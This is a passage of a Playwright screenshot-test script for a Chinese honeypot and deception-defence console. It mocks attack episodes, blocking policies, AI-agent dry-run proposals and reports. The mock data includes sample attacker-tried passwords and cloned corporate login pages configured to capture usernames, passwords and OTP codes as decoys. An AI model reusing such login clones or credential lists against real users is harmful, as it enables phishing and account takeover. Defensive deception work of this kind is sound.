        incident: { id: 'inc-demo-01', source_ip: ep.source_ip, service: 'multi-stage' },
      });
    }
    if (path.startsWith('/episodes/')) {
      const id = decodeURIComponent(path.split('/')[2]);
      const ep = demoEpisodes.find((e) => e.id === id) || demoEpisodes[0];
      const dossier = demoDossiers.find((d) => d.id === ep.dossier_id) || demoDossiers[0];
      return reply({
        episode: ep,
        dossier,
        timeline: [
          {
            kind: 'event',
            id: 'evt-ep-tl-01',
            ts: isoAgo(18 * 3600_000),
            event_type: 'web.request',
            service: 'https',
            title: 'WAF 牵引捕获 SQLi 探测请求',
            dst_ip: '192.0.2.12',
            dst_port: 18443,
            node_id: 'node-dmz-01',
            node_name: 'DMZ-Edge-01',
            summary: '携带 HMAC 验签头导入诱捕门户并触发异常参数识别',
          },
          {
            kind: 'alert',
            id: 'alt-ep-tl-02',
            ts: isoAgo(6 * 3600_000),
            level: 'critical',
            service: 'ssh',
            title: '命中追踪令牌凭据并尝试横向访问',
            dst_ip: '10.20.0.21',
            dst_port: 22,
            node_id: 'node-prod-01',
            node_name: 'Prod-App-01',
            summary: '关联诱饵 bc-db-dmz-01，触发有序杀伤链 WebShell→RCE',
          },
        ],
        targets: [
          {
            dst_ip: '192.0.2.12',
            node_id: 'node-dmz-01',
            node_name: 'DMZ-Edge-01',
            services: ['https', 'ssh'],
            event_count: 196,
            first_seen_at: isoAgo(18 * 3600_000),
            last_seen_at: isoAgo(3 * 60_000),
          },
        ],
      });
    }
    if (path === '/dossiers') {
      const filtered = demoDossiers.filter((d) => {
        if (params.status && d.status !== params.status) return false;
        if (params.actor_class && d.actor_class !== params.actor_class) return false;
        if (params.q && !JSON.stringify(d).toLowerCase().includes(params.q.toLowerCase())) return false;
        return true;
      });
      return reply({ items: filtered, total: filtered.length });
    }
    if (path.startsWith('/dossiers/')) {
      const id = decodeURIComponent(path.split('/')[2]);
      const dos = demoDossiers.find((d) => d.id === id) || demoDossiers[0];
      return reply({ dossier: dos, episodes: demoEpisodes.filter((e) => e.dossier_id === dos.id) });
    }
    if (path === '/web-bundles') {
      const bundles = [
        {
          id: 'wb-01',
          sha256: 'b4a91f38e9c10283746519283746519283746519283746519283746519283746',
          name: 'enterprise-sso-clone',
          source_url: 'https://sso.corp.internal',
          favicon_mmh3: -1482910421,
          file_count: 18,
          total_bytes: 284160,
          capture_fields: { action_path: '/api/login', method: 'POST', capture_fields: ['username', 'password', 'otp_code'] },
          created_at: isoAgo(36 * 3600_000),
        },
        {
          id: 'wb-02',
          sha256: 'c8f12e45a7b90123456789abcdef0123456789abcdef0123456789abcdef9876',
          name: 'internal-oa-clone',
          source_url: 'https://oa.corp.internal/login',
          favicon_mmh3: 982147321,
          file_count: 24,
          total_bytes: 412800,
          capture_fields: { action_path: '/auth/signin', method: 'POST', capture_fields: ['account', 'secret'] },
          created_at: isoAgo(72 * 3600_000),
        },
      ];
      return reply({ items: bundles, total: bundles.length });
    }
    if (path.startsWith('/web-bundles/') && path.endsWith('/preview-ticket') && req.method() === 'POST') {
      return reply({
        preview_url: '/api/v1/pot-services/ruoyi/preview-site/1999999999.0123456789abcdef0123456789abcdef/index.html',
        expires_at: isoAhead(5 * 60_000),
      });
    }
    if (path === '/response/policies') {
      const rpList = [
        {
          id: 'rp-01',
          name: '追踪令牌命中自动抓包',
          enabled: true,
          network_domain_id: DMZ_DOMAIN_ID,
          network_domain_name: '互联网边界 DMZ',
          trigger_stage: 'lateral_pivot',
          min_risk_score: 85,
          action: 'capture_pcap',
          duration_sec: 300,
          pcap_max_bytes: 16 << 20,
          last_triggered_at: isoAgo(12 * 60_000),
        },
        {
          id: 'rp-02',
          name: '载荷驻留阶段入站阻断',
          enabled: true,
          network_domain_id: PROD_DOMAIN_ID,
          network_domain_name: '生产核心 VLAN 120',
          trigger_stage: 'payload_staging',
          min_risk_score: 90,
          action: 'block_ingress',
          duration_sec: 1800,
          last_triggered_at: isoAgo(4 * 60_000),
        },
        {
          id: 'rp-03',
          name: '凭据爆破自适应连接限速',
          enabled: true,
          network_domain_id: DMZ_DOMAIN_ID,
          network_domain_name: '互联网边界 DMZ',
          trigger_stage: 'credential_access',
          min_risk_score: 75,
          action: 'rate_limit',
          duration_sec: 900,
          rate_per_sec: 5,
          burst: 10,
        },
      ];
      return reply({ items: rpList, total: rpList.length });
    }
    if (path === '/response/leases') {
      const rlList = [
        {
          id: 'rl-01',
          lease_id: 'rl-01',
          node_id: 'node-dmz-01',
          node_name: 'DMZ-Edge-01',
          network_domain_id: DMZ_DOMAIN_ID,
          network_domain_name: '互联网边界 DMZ',
          episode_id: 'ep-01',
          attacker_ip: '203.0.113.55',
          action: 'block_ingress',
          status: 'active',
          applied_digest: 'sha256:9f82a10c4e2b',
          protected_check: 'passed',
          protected_passed: true,
          expires_at: isoAhead(28 * 60_000),
          created_at: isoAgo(2 * 60_000),
        },
        {
          id: 'rl-02',
          lease_id: 'rl-02',
          node_id: 'node-edge-05',
          node_name: 'Edge-DMZ-Relay-05',
          network_domain_id: DMZ_DOMAIN_ID,
          network_domain_name: '互联网边界 DMZ',
          episode_id: 'ep-03',
          attacker_ip: '198.51.100.88',
          action: 'rate_limit',
          rate_per_sec: 5,
          burst: 10,
          status: 'active',
          applied_digest: 'sha256:4a7b2e19c3f0',
          protected_check: 'passed',
          protected_passed: true,
          expires_at: isoAhead(14 * 60_000),
          created_at: isoAgo(5 * 60_000),
        },
        {
          id: 'rl-03',
          lease_id: 'rl-03',
          node_id: 'node-sandbox-06',
          node_name: 'Sandbox-Core-06',
          network_domain_id: VPC_DOMAIN_ID,
          network_domain_name: '云上 VPC-East',
          episode_id: 'ep-02',
          attacker_ip: '10.20.4.91',
          action: 'capture_pcap',
          pcap_max_bytes: 16 << 20,
          status: 'active',
          applied_digest: 'sha256:7d3c8f11e5a9',
          protected_check: 'passed',
          protected_passed: true,
          expires_at: isoAhead(4 * 60_000),
          created_at: isoAgo(1 * 60_000),
        },
      ];
      return reply({ items: rlList, total: rlList.length });
    }
    if (path === '/mcp/status') {
      return reply({
        enabled: true,
        endpoint: '/api/v1/mcp',
        proposal_ttl_sec: 1800,
        tools: [
          { name: 'list_episodes', description: '查询攻击事件（脱敏只读）' },
          { name: 'list_dossiers', description: '查询攻击者画像（脱敏只读）' },
          { name: 'propose_response_lease', description: '生成封禁与响应提案（Dry-Run）' },
          { name: 'propose_traction_lease', description: '生成 WAF 牵引提案（Dry-Run）' },
          { name: 'propose_node_quarantine', description: '生成节点隔离提案（Dry-Run）' },
          { name: 'propose_persona_apply', description: '生成主机指纹配置提案（Dry-Run）' },
        ],
      });
    }
    if (path === '/proposals') {
      const propList = [
        {
          id: 'prop-01',
          proposer_user_id: 'secops-ai-agent',
          delegation_id: 'dt-demo-01',
          action_kind: 'block_ingress',
          network_domain_id: DMZ_DOMAIN_ID,
          network_domain_name: '互联网边界 DMZ',
          canonical_params: { attacker_ip: '203.0.113.55', ttl_seconds: 1800, node_id: 'node-dmz-01' },
          proposal_sha256: '4f8d21a9e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b',
          protected_check: 'passed',
          blast_radius: { scope: 'single_attacker_ip', affected_nodes: ['node-dmz-01'], max_ttl_seconds: 1800 },
          rollback_preview: 'POST /api/v1/response/leases/rl-01/revoke (或到期自动撤销 nftables drop 规则)',
          status: 'pending',
          expires_at: isoAhead(15 * 60_000),
          created_at: isoAgo(60_000),
        },
        {
          id: 'prop-02',
          proposer_user_id: 'secops-ai-agent',
          delegation_id: 'dt-demo-02',
          action_kind: 'traction.lease',
          network_domain_id: PROD_DOMAIN_ID,
          network_domain_name: '生产核心 VLAN 120',
          canonical_params: { attacker_ip: '198.51.100.88', connector_id: 'conn-safeline', ttl_seconds: 3600 },
          proposal_sha256: '9b2c14e8f7a6054321fedcba9876543210fedcba9876543210fedcba987654',
          protected_check: 'passed',
          blast_radius: { scope: 'single_attacker_ip', affected_connectors: ['Core-雷池 SafeLine'] },
          rollback_preview: 'DELETE /api/v1/steering/traction/leases/lease-waf-02',
          status: 'pending',
          expires_at: isoAhead(22 * 60_000),
          created_at: isoAgo(180_000),
        },
      ];
      return reply({ items: propList, total: propList.length });
    }
    if (path === '/auth/delegation-tokens') {
      return reply([
        {
          id: 'dt-demo-01',
          user_id: 'secops-admin',
          max_role: 'operator',
          network_domain_id: DMZ_DOMAIN_ID,
          network_domain_name: '互联网边界 DMZ',
          scopes: ['investigation:read', 'response:propose'],
          token_prefix: 'hdt_dmz1',
          expires_at: isoAhead(24 * 60_000),
          created_at: isoAgo(6 * 60_000),
        },
        {
          id: 'dt-demo-02',
          user_id: 'secops-admin',
          max_role: 'operator',
          network_domain_id: PROD_DOMAIN_ID,
          network_domain_name: '生产核心 VLAN 120',
          scopes: ['investigation:read'],
          token_prefix: 'hdt_prd2',
          expires_at: isoAhead(50 * 60_000),
          created_at: isoAgo(10 * 60_000),
        },
      ]);
    }

    if (path === '/alert-channels') {
      return reply([
        { id: 'ch-wecom-01', name: 'SOC 企业微信群', type: 'wecom', enabled: true },
        { id: 'ch-smtp-01', name: '安全值班邮件 (SMTP)', type: 'email', enabled: true },
        { id: 'ch-soar-01', name: 'SOAR 自动编排网关', type: 'soar', enabled: true },
      ]);
    }
    if (path === '/credential-resources') {
      const creds = [
        { event_id: 'evt-cred-01', ts: isoAgo(3 * 60_000), src_ip: '203.0.113.55', geo: '美国', username: 'admin', password: 'Admin@2026!', auth_response: '', mechanism: 'form', service_code: 'ruoyi', service_name: '若依管理系统' },
        { event_id: 'evt-cred-02', ts: isoAgo(11 * 60_000), src_ip: '198.51.100.88', geo: '新加坡', username: 'root', password: 'Root#12345', auth_response: '', mechanism: 'password', service_code: 'ssh', service_name: 'SSH 服务' },
        { event_id: 'evt-cred-03', ts: isoAgo(24 * 60_000), src_ip: '192.0.2.77', geo: '德国', username: 'corp\\backup_svc', password: '', auth_response: 'NTLMv2:a4f9c2...81e0', mechanism: 'ntlmv2', service_code: 'smb', service_name: 'SMB 文件共享' },
        { event_id: 'evt-cred-04', ts: isoAgo(38 * 60_000), src_ip: '203.0.113.104', geo: '日本', username: 'db_readonly', password: 'db_demo_2026', auth_response: 'mysql_native:7c12...9b44', mechanism: 'mysql_native_password', service_code: 'mysql', service_name: 'MySQL 数据库' },
        { event_id: 'evt-cred-05', ts: isoAgo(52 * 60_000), src_ip: '198.51.100.42', geo: '中国香港', username: 'sslvpn_ops', password: 'Vpn@2026!', auth_response: '', mechanism: 'form', service_code: 'fortigate-sslvpn', service_name: 'FortiGate SSL-VPN' },
        { event_id: 'evt-cred-06', ts: isoAgo(71 * 60_000), src_ip: '10.20.4.91', geo: '内网地址', username: 'default', password: 'redis_pass_01', auth_response: '', mechanism: 'auth', service_code: 'redis', service_name: 'Redis 缓存' },
        { event_id: 'evt-cred-07', ts: isoAgo(96 * 60_000), src_ip: '203.0.113.55', geo: '美国', username: 'ftpuser', password: 'Qwert@9988', auth_response: '', mechanism: 'password', service_code: 'ftp', service_name: 'FTP 服务' },
        { event_id: 'evt-cred-08', ts: isoAgo(134 * 60_000), src_ip: '198.51.100.88', geo: '新加坡', username: 'administrator', password: 'P@ssw0rd!', auth_response: '', mechanism: 'mstshash', service_code: 'rdp', service_name: 'RDP 远程桌面' },
      ];
      let filtered = creds;
      if (params.service) filtered = filtered.filter((c) => c.service_code === params.service);
      if (params.q) {
        const q = params.q.toLowerCase();
        filtered = filtered.filter((c) => JSON.stringify(c).toLowerCase().includes(q));
      }
      return reply({
        items: filtered,
        total: params.service || params.q ? filtered.length : 128,
        page: Number(params.page || 1),
        page_size: Number(params.page_size || 20),
        sensitive_visible: true,
        top_usernames: [
          { value: 'root', count: 42 },
          { value: 'admin', count: 31 },
          { value: 'administrator', count: 19 },
          { value: 'db_readonly', count: 14 },
          { value: 'sslvpn_ops', count: 9 },
        ],
        top_passwords: [
          { value: 'Admin@2026!', count: 27 },
          { value: 'Root#12345', count: 21 },
          { value: 'P@ssw0rd!', count: 18 },
          { value: 'Qwert@9988', count: 11 },
          { value: 'redis_pass_01', count: 8 },
        ],
      });
    }
    const reportSnapshot = {
      title: '2026年第52周安全运营周报',
      period: {
        period_type: 'weekly',
        start: isoAgo(7 * 86_400_000),
        end: new Date(NOW).toISOString(),
        display_start: dayKey(6),
        display_end: dayKey(0),
        timezone: 'Asia/Shanghai',
        label: '本周',
      },
      previous_period: {
        period_type: 'weekly',
        start: isoAgo(14 * 86_400_000),
        end: isoAgo(7 * 86_400_000),
        display_start: dayKey(13),
        display_end: dayKey(7),
        timezone: 'Asia/Shanghai',
        label: '上周',
      },
      deltas: {
        label: '较上周',
        total_events: { current: 7713, previous: 6240, delta: 1473, pct: 23.6 },
        total_alerts: { current: 184, previous: 211, delta: -27, pct: -12.8 },
        pending_alerts: { current: 4, previous: 7, delta: -3, pct: -42.9 },
        episode_count: { current: 28, previous: 23, delta: 5, pct: 21.7 },
        high_risk_episodes: { current: 6, previous: 4, delta: 2, pct: 50.0 },
        dossier_count: { current: 9, previous: 7, delta: 2, pct: 28.6 },
        credential_count: { current: 128, previous: 94, delta: 34, pct: 36.2 },
      },
      posture_snapshot_at: new Date(NOW).toISOString(),
      generated_at: new Date(NOW).toISOString(),
      partial_data: false,
      data_warnings: [],
      kpis: {
        total_events: 7713,
        total_alerts: 184,
        pending_alerts: 4,
        critical_alerts: 12,
        high_alerts: 46,
        episode_count: 28,
        active_episodes: 5,
        high_risk_episodes: 6,
        dossier_count: 9,
        confirmed_dossiers: 3,
        credential_count: 128,
        canary_hits: 4,
        canary_period_triggered: 2,
        total_nodes: nodes.length,
        online_nodes: nodes.length,
        total_pots: pots.length,
        running_pots: pots.length,
        mitre_covered_techniques: 61,
        mitre_total_techniques: 93,
      },
      event_trends: [
        { day: dayKey(6), count: 612 },
        { day: dayKey(5), count: 845 },
        { day: dayKey(4), count: 734 },
        { day: dayKey(3), count: 1190 },
        { day: dayKey(2), count: 956 },
        { day: dayKey(1), count: 1528 },
        { day: dayKey(0), count: 1848 },
      ],
      alert_severity: [
        { label: 'critical', count: 12 },
        { label: 'high', count: 46 },
        { label: 'medium', count: 82 },
        { label: 'low', count: 44 },
      ],
      episode_stages: [
        { label: 'recon', count: 9 },
        { label: 'probing', count: 6 },
        { label: 'credential_access', count: 7 },
        { label: 'lateral_pivot', count: 4 },
        { label: 'payload_staging', count: 2 },
      ],
      service_distribution: [
        { label: 'https', count: 2940 },
        { label: 'ssh', count: 1820 },
        { label: 'mysql', count: 1090 },
        { label: 'smb', count: 865 },
        { label: 'redis', count: 540 },
        { label: 'fortigate-sslvpn', count: 458 },
      ],
      top_alerts: [
        { id: 'alt-rep-01', created_at: isoAgo(3 * 60_000), level: 'critical', status: 'new', title: 'WAF 牵引捕获高危 SQL 注入联合查询探测', source_ip: '203.0.113.55', service: 'https' },
        { id: 'alt-rep-02', created_at: isoAgo(18 * 60_000), level: 'critical', status: 'new', title: '追踪令牌 bc-db-dmz-01 触发内网横向访问', source_ip: '10.20.4.91', service: 'smb' },
        { id: 'alt-rep-03', created_at: isoAgo(45 * 60_000), level: 'high', status: 'acknowledged', title: 'SSH 高频凭据喷洒命中多组弱口令', source_ip: '198.51.100.88', service: 'ssh' },
      ],
      top_episodes: [
        { id: 'ep-01', source_ip: '203.0.113.55', stage: 'payload_staging', risk_score: 94, actor_class: 'interactive_human' },
        { id: 'ep-02', source_ip: '10.20.4.91', stage: 'lateral_pivot', risk_score: 86, actor_class: 'autonomous_crawler' },
        { id: 'ep-03', source_ip: '198.51.100.88', stage: 'credential_access', risk_score: 79, actor_class: 'headless_browser' },
      ],
      top_attackers: [
        { source_ip: '203.0.113.55', geo: '美国', event_count: 1482 },
        { source_ip: '198.51.100.88', geo: '新加坡', event_count: 964 },
        { source_ip: '203.0.113.104', geo: '日本', event_count: 712 },
      ],
      credentials: [
        { event_id: 'evt-cred-01', username: 'admin', password: '••••••••', service: 'ruoyi', source_ip: '203.0.113.55' },
        { event_id: 'evt-cred-02', username: 'root', password: '••••••••', service: 'ssh', source_ip: '198.51.100.88' },
      ],
      canary_summary: [
        { name: '财务备份数据库凭据', token_kind: 'db_profile', source_node_name: 'DMZ-Edge-01', hit_count: 2 },
        { name: '云控制台只读密钥', token_kind: 'aws_credentials', source_node_name: 'Prod-App-01', hit_count: 2 },
      ],
      recommendations: [
        '优先处置 203.0.113.55 的 payload_staging 攻击事件，并复核关联的追踪令牌泄露节点。',
        '针对 SSH 与 FortiGate SSL-VPN 高频弱口令爆破源启用有限 TTL 的封禁或限速租约。',
      ],
    };
    const reportLibrary = [
      {
        id: 'rep-w15-01',
        title: '2026年第52周安全运营周报',
        period_type: 'weekly',
        period_start: reportSnapshot.period.start,
        period_end: reportSnapshot.period.end,
        timezone: 'Asia/Shanghai',
        status: 'ready',
        partial_data: false,
        data_warnings: [],
        summary: {
          period_type: 'weekly',
          total_events: 7713,
          total_alerts: 184,
          pending_alerts: 4,
          episode_count: 28,
          high_risk_episodes: 6,
          dossier_count: 9,
          credential_count: 128,
          canary_hits: 4,
          online_nodes: nodes.length,
          total_nodes: nodes.length,
          partial_data: false,
          warning_count: 0,
        },
        created_by: 'admin',
        created_by_name: '系统管理员',
        generated_at: new Date(NOW).toISOString(),
        created_at: new Date(NOW).toISOString(),
        snapshot: reportSnapshot,
      },
      {
        id: 'rep-w15-02',
        title: '2026年12月安全态势月报（生产核心 VLAN 120）',
        period_type: 'monthly',
        network_domain_id: PROD_DOMAIN_ID,
        network_domain_name: '生产核心 VLAN 120',
        period_start: isoAgo(28 * 86_400_000),
        period_end: new Date(NOW).toISOString(),
        timezone: 'Asia/Shanghai',
        status: 'ready',
        partial_data: false,
        data_warnings: [],
        summary: {
          period_type: 'monthly',
          total_events: 28410,
          total_alerts: 612,
          pending_alerts: 4,
          episode_count: 89,
          high_risk_episodes: 17,
          dossier_count: 24,
          credential_count: 416,
          canary_hits: 7,
          online_nodes: nodes.length,
          total_nodes: nodes.length,
          partial_data: false,
          warning_count: 0,
        },
        created_by: 'scheduler',
        created_by_name: '定时任务',
        generated_at: isoAgo(24 * 3600_000),
        created_at: isoAgo(24 * 3600_000),
        snapshot: reportSnapshot,
      },
    ];
    if (path === '/reports/overview') return reply(reportSnapshot);
    if (path === '/reports' && req.method() === 'GET') {
      return reply({ items: reportLibrary, total: reportLibrary.length, page: 1, page_size: 15 });
    }
    if (path.startsWith('/reports/') && path.endsWith('/export')) {
      return route.fulfill({
        status: 200,
        headers: { 'Content-Type': 'text/html; charset=utf-8', 'X-Content-Type-Options': 'nosniff' },
        body: '<!doctype html><html><body><h1>2026年第52周安全运营周报</h1><p>脱敏报告预览</p></body></html>',
      });
    }
    if (path.startsWith('/reports/') && req.method() === 'GET') {
      const id = decodeURIComponent(path.slice('/reports/'.length));
      return reply(reportLibrary.find((r) => r.id === id) || reportLibrary[0]);
    }
    if (path === '/report-schedules') {
      return reply({
        items: [
          {
            id: 'sch-01',
            name: '每周一安全运营周报',
            period_type: 'weekly',
            timezone: 'Asia/Shanghai',
            run_hour: 9,
            run_minute: 0,
            day_of_week: 1,
            network_domain_id: PROD_DOMAIN_ID,
            channel_ids: ['ch-wecom-01', 'ch-smtp-01'],
            enabled: true,
            next_run_at: isoAhead(24 * 3600_000),
            last_run_at: isoAgo(6 * 86_400_000),
            last_report_id: 'rep-w15-01',
            last_status: 'ready',
            last_error: '',
            revision: 2,
          },
        ],
        total: 1,
        page: 1,
        page_size: 20,
      });
    }

    return reply({ items: [], total: 0 });
  });

  let inThirdPartyPersonaShowcase = false;
  const page = await context.newPage();
  page.setDefaultTimeout(12_000);
  page.on('pageerror', (e) => {
    if (!inThirdPartyPersonaShowcase) errors.push(`Page error: ${e.message}`);
  });
  page.on('console', (msg) => {
    if (msg.type() === 'error' && !inThirdPartyPersonaShowcase) {
      const text = msg.text();
      if (text.includes('Permissions policy violation: unload')) return;
      errors.push(`Console error: ${text}`);
    }
  });

  const settle = async () => {
    await page.waitForLoadState('networkidle').catch(() => {});
    await page.evaluate(() => document.fonts?.ready);
    await page.mouse.move(0, 0);
    await page.waitForTimeout(320);
  };

  const snap = async (name) => {
    await settle();
    const outPath = join(outDir, `${name}.png`);
    const raw = await page.screenshot({ animations: 'disabled' });
    const clean = stripAncillaryPngChunks(raw);
    await writeFile(outPath, clean);
    console.log(`Captured ${name}.png (${clean.length} bytes)`);
  };

  // 1. overview
  await page.goto(`${base}/dashboard`);
  await page.getByText('1,842').first().waitFor();
  await page.getByText('日志降噪与关联概览').first().waitFor();
  await page.getByText('优先处置 Top-5').first().waitFor();
  await page.getByText('203.0.113.55').first().waitFor();
  await page.getByText('WAF 牵引捕获高危 SQL 注入联合查询探测').first().waitFor();
  const footText = await page.locator('.sider-foot').innerText();
  assert.ok(footText.includes('运行正常'), `Expected 运行正常 in .sider-foot, got: ${footText}`);
  assert.ok(footText.includes('v1.1.0'), `Expected v1.1.0 in .sider-foot, got: ${footText}`);
  assert.ok(!footText.includes('运行指标已更新'), `Stale footer text found: ${footText}`);
  await snap('overview');

  // 2. steering-waf
  await page.goto(`${base}/steering?tab=waf`);
  await page.getByText('203.0.113.55').waitFor();
  await snap('steering-waf');

  // 3. steering-waf-snippets
  await page.getByRole('button', { name: /WAF 连接器/ }).click();
  await page.getByRole('button', { name: '接入代码' }).first().click();
  await page.getByText('Pull Feed 地址').waitFor();
  await page.getByText(/access_by_lua_block/).waitFor();
  await snap('steering-waf-snippets');

  // 4. steering-darkip
  await page.goto(`${base}/steering?tab=darkip`);
  await page.getByText('10.20.4.200').first().waitFor();
  await page.getByRole('button', { name: /空闲 IP 候选测算/ }).click();
  const darkipDrawer = page.locator('.arco-drawer:visible');
  await darkipDrawer.locator('.arco-select-view').first().click();
  await page.locator('.arco-select-option:visible').filter({ hasText: '生产核心 VLAN 120' }).click();
  await page.getByPlaceholder('目标网段 CIDR，如 192.0.2.0/28').fill('10.20.4.0/28');
  await page.getByRole('button', { name: '计算候选' }).click();
  await page.getByText('10.20.4.3').waitFor();
  await page.getByText('受保护关键地址').first().waitFor();
  await darkipDrawer.locator('.arco-form-item').filter({ hasText: '承接引流 / 监听节点' }).locator('.arco-select-view').click();
  await page.locator('.arco-select-option:visible').filter({ hasText: 'DMZ-Edge-01' }).click();
  await darkipDrawer.locator('.arco-form-item').filter({ hasText: '关联网络设备' }).locator('.arco-select-view').click();
  await page.locator('.arco-select-option:visible').filter({ hasText: 'Core-S12700-Switch' }).click();
  await darkipDrawer.locator('.arco-form-item').filter({ hasText: '绑定网卡名' }).locator('input').fill('ens192');
  await snap('steering-darkip');

  // 5. steering-pbr-commands
  await page.goto(`${base}/steering?tab=darkip`);
  await page.getByText('10.20.4.200').first().waitFor();
  await page.getByRole('button', { name: '路由与回执' }).first().click();
  await page.getByText(/ip route-static vpn-instance/).first().waitFor();
  await page.getByText(/undo ip route-static/).waitFor();
  await snap('steering-pbr-commands');

  // 6. network-domains
  await page.goto(`${base}/steering`);
  await page.getByRole('button', { name: '网络域与保护地址', exact: true }).click();
  await page.locator('.network-domains').getByText('生产核心 VLAN 120').waitFor();
  await page.locator('.network-domains').getByText('云上 VPC-East').waitFor();
  await snap('network-domains');

  // 7. coverage-scopes
  await page.goto(`${base}/dashboard?check=addresses`);
  await page.locator('.coverage-scopes').getByText('生产核心业务网段').click();
  await page.locator('.coverage-scopes').getByText('2 个实例精确绑定').waitFor();
  await page.locator('.coverage-scopes').getByText('节点所属网络域与清单不一致').waitFor();
  await snap('coverage-scopes');

  // 8. agent-health
  await page.goto(`${base}/nodes`);
  await page.locator('tr').filter({ hasText: 'DMZ-Edge-01' }).locator('.arco-table-expand-icon-cell button').click();
  await page.getByText('接入模式：中继接入').waitFor();
  await page.getByText('ens192', { exact: true }).waitFor();
  await page.getByText('18 ms').waitFor();
  await snap('agent-health');

  // 9. node-onboarding
  await page.goto(`${base}/nodes`);
  await page.locator('tr').filter({ hasText: 'DMZ-Edge-01' }).getByRole('button', { name: '安装', exact: true }).click();
  const installModal = page.locator('.arco-modal:visible');
  await installModal.getByText('macOS (Darwin)').waitFor();
  await installModal.getByText('macOS (Darwin)').click();
  await installModal.getByText(/install-agent-darwin\.sh/).waitFor();
  await snap('node-onboarding');

  // 10. pots-matrix
  await page.goto(`${base}/pots`);
  await page.getByText('财务门户 HTTPS').first().waitFor();
  await page.getByText('OT Modbus 网关').first().waitFor();
  await snap('pots-matrix');

  // 11. instances
  await page.locator('tr').filter({ hasText: '财务门户 HTTPS' }).getByRole('button', { name: '编辑' }).click();
  await page.locator('.pot-editor').getByText('业务对话').waitFor();
  await snap('instances');

  // 12. decoys
  await page.goto(`${base}/decoys`);
  await page.getByText('财务备份数据库凭据').first().waitFor();
  await page.getByRole('button', { name: '云资产与身份标记', exact: true }).click();
  await page.locator('.asset-markers').getByText('LAB-CLOUD-000108').waitFor();
  await snap('decoys');

  // 13. templates (2-Pane YAML + Live Sandboxed Preview Studio)
  await page.goto(`${base}/templates`);
  await page.getByText('enterprise-oa-portal').first().waitFor();
  await page.locator('tr').filter({ hasText: 'enterprise-oa-portal' }).getByRole('button', { name: '编辑' }).click();
  await page.locator('iframe[title="template-live-preview"]').waitFor();
  await page.getByText('实时沙箱预览', { exact: true }).waitFor();
  await page.waitForTimeout(300);
  await snap('templates');

  // 14. alerts-incidents
  await page.goto(`${base}/alerts`);
  await page.getByRole('button', { name: 'WAF 牵引捕获高危 SQL 注入联合查询探测' }).first().click();
  await page.locator('#alert-context').getByText('SOAR 自动研判编排网关').waitFor();
  await snap('alerts-incidents');

  // 15. attack-events
  await page.goto(`${base}/events?view=raw`);
  await page.getByRole('button', { name: '更多筛选' }).click();
  await page.locator('#event-target-fields').waitFor();
  await page.getByText('WAF 牵引').first().waitFor();
  await page.getByText('空闲 IP 引流').first().waitFor();
  await snap('attack-events');

  const scrollVisibleDrawer = async (px) => {
    await page.locator('.arco-drawer:visible').last().evaluate((drawer, top) => {
      for (const el of [drawer, ...drawer.querySelectorAll('*')]) {
        if (el.scrollHeight > el.clientHeight + 20) el.scrollTop = top;
      }
    }, px);
  };

  // 16. event-evidence
  await page.goto(`${base}/events?view=raw&event_id=evt-waf-sqli-01`);
  await page.locator('.evidence-drawer').getByText('HMAC 签名校验').waitFor();
  await page.locator('.evidence-drawer').getByText(/X-Honeynet-Traction-Sig: \[REDACTED\]/).waitFor();
  await scrollVisibleDrawer(210);
  await snap('event-evidence');

  // 17. interaction-timeline
  await page.goto(`${base}/events?view=raw&event_id=evt-interact-06`);
  await page.locator('.interaction-trail').getByText('本机模型').first().waitFor();
  await page.locator('.interaction-trail').getByText('本地回退').waitFor();
  await snap('interaction-timeline');

  // 18. attack-sources
  await page.goto(`${base}/intel`);
  await page.getByText('WAF 牵引 248').waitFor();
  await page.getByText('空闲 IP 64').waitFor();
  await snap('attack-sources');

  // 19. scan-awareness
  await page.goto(`${base}/scanners`);
  await page.getByText('203.0.113.104').first().waitFor();
  await page.locator('.desktop-nav-trigger').click();
  await snap('scan-awareness');
  await page.locator('.desktop-nav-trigger').click();

  // 20. pi-review
  await page.goto(`${base}/dashboard`);
  await page.getByRole('button', { name: '运营简报', exact: true }).click();
  await page.locator('.pi-briefing').getByText('流量牵引与网络域').waitFor();
  await page.locator('.pi-briefing').getByText('AI 交互核查').waitFor();
  await settle();
  await scrollVisibleDrawer(460);
  await snap('pi-review');

  // 21. monitor
  await page.goto(`${base}/screen`);
  await page.locator('.screen-map').getByText('欺骗防御运行链路').waitFor();
  await page.locator('.screen-map').getByText('203.0.113.55').waitFor();
  await page.locator('.screen-sources li').nth(6).waitFor().catch(() => {});
  await snap('monitor');

  // 22. canary-causal-graph
  await page.goto(`${base}/decoys?tab=canary`);
  await page.getByText('诱饵泄露溯源图').waitFor();
  await page.getByText('203.0.113.55').first().waitFor();
  await snap('canary-causal-graph');

  // 23. artifact-vault
  await page.goto(`${base}/events?view=artifacts&event_id=evt-canary-01`);
  await page.getByText('e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855').first().waitFor();
  await page.locator('.evidence-drawer').getByText('捕获样本摘要（2）').waitFor();
  await scrollVisibleDrawer(680);
  await snap('artifact-vault');

  // 24. host-personas
  await page.goto(`${base}/pots`);
  await page.getByRole('button', { name: '主机指纹配置' }).click();
  await page.locator('.persona-drawer').getByText('Linux 业务应用节点').first().waitFor();
  await page.locator('.persona-drawer').getByText('工控/OT', { exact: true }).waitFor();
  await snap('host-personas');

  // 25. steering-bgp
  await page.goto(`${base}/steering?tab=darkip`);
  await page.getByRole('button', { name: 'BGP 路由宣告' }).click();
  await page.getByText('core-rr-dmz-01').waitFor();
  await page.getByText('已建立', { exact: true }).first().waitFor();
  await page.getByText('65000:666').waitFor();
  await snap('steering-bgp');

  // 26. service-preview (Services 780px Multi-Asset Sandboxed Web Persona Drawer + Clone button)
  await page.goto(`${base}/services`);
  await page.getByText('若依管理系统').first().waitFor();
  await page.locator('tr').filter({ hasText: '若依管理系统' }).getByRole('button', { name: '详情' }).click();
  await page.locator('iframe[title="web-persona-preview"]').waitFor();
  await page.getByText('生产级原始页面资源').waitFor();
  await page.getByText('静态资源: 30 项').waitFor();
  await page.getByText('派生为自定义模板').waitFor();
  await page.waitForTimeout(500);
  await snap('service-preview');

  // Verify upgraded Wave 7 views render cleanly without errors
  const verifyDir = process.env.VERIFY_PREVIEWS_DIR ? resolve(process.env.VERIFY_PREVIEWS_DIR) : '';
  if (verifyDir) await mkdir(verifyDir, { recursive: true });
  const snapVerify = async (name) => {
    await settle();
    if (!verifyDir) return;
    const raw = await page.screenshot({ animations: 'disabled' });
    await writeFile(join(verifyDir, `${name}.png`), stripAncillaryPngChunks(raw));
  };

  await page.goto(`${base}/alerts?tab=episodes`);
